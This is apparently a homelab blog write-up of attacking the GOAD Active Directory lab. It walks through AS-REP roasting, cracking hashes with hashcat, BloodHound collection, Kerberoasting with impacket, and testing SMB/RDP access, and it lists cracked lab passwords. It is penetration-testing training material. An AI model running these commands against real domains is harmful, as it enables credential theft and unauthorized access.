---
title: GOAD - Attacking Enumerated Users
categories:
  - homelab
tags:
  - active-directory
  - red-team
  - goad
  - homelab
---
Throughout this attack phase, I'll be referencing [Orange Cyberdefense's Active Directory Mindmap](https://orange-cyberdefense.github.io/ocd-mindmaps/img/mindmap_ad_dark_classic_2025.03.excalidraw.svg)


# ASREP - Roasting

I start by blind-asrep roasting both domains with the user file we've created, and get a hit on brandon.stark

![[Pasted image 20261214145343.png]]

We can then crack the hash with hashcat

```
hashcat -m 18200 asrep-hash /usr/share/wordlists/rockyou.txt 
```

![[Pasted image 20261214150953.png]]


# Valid credentials 


Now that we have valid credentials, we can continue our enumeration of the `north.sevenkingdoms.local` domain. The simplest is to just run bloodhound for both domains

```
bloodhound-python -d north.sevenkingdoms.local -u 'brandon.stark@north.sevenkingdoms.local' -p 'iseedeadpeople' -dc winterfell.north.sevenkingdoms.local -ns 192.168.56.11 -c all --zip
```

```
bloodhound-python -d sevenkingdoms.local -u 'brandon.stark@north.sevenkingdoms.local' -p 'iseedeadpeople' -dc kingslanding.sevenkingdoms.local -ns 192.168.56.11 -c all --zip
```

![[Pasted image 20261214152328.png]]

Now we can take the zip file outputted and put it into our GUI. We are looking for ACL and Delegation misconfigurations, but this will also give us an overview of the system as a whole. 


# Kerberoasting

Since we have a valid user:password, we can try kerberoasting

```
impacket-GetUserSPNs -request -dc-ip 192.168.56.11 north.sevenkingdoms.local/brandon.stark:iseedeadpeople
```

![[Pasted image 20261215131058.png]]

Note that the hashes are all different, meaning they may be using a salt. 

Cracking the passwords reveal the following
```
jon.snow:iknownothing
sansa.stark:345ertdfg
```

`sql_svc` password is unknown.

# Checking for Access

Now that we have some valid credentials I'll test for generic access to systems via smb, winrm and rdp using nxc

![[Pasted image 20261215132945.png]]

We have RDP access and SMB access to all machines in the `north.sevenkingdoms.local` domain, which applies to the other two users we have credentials to, nice. Testing RDP works as well

![[Pasted image 20261215133555.png]]


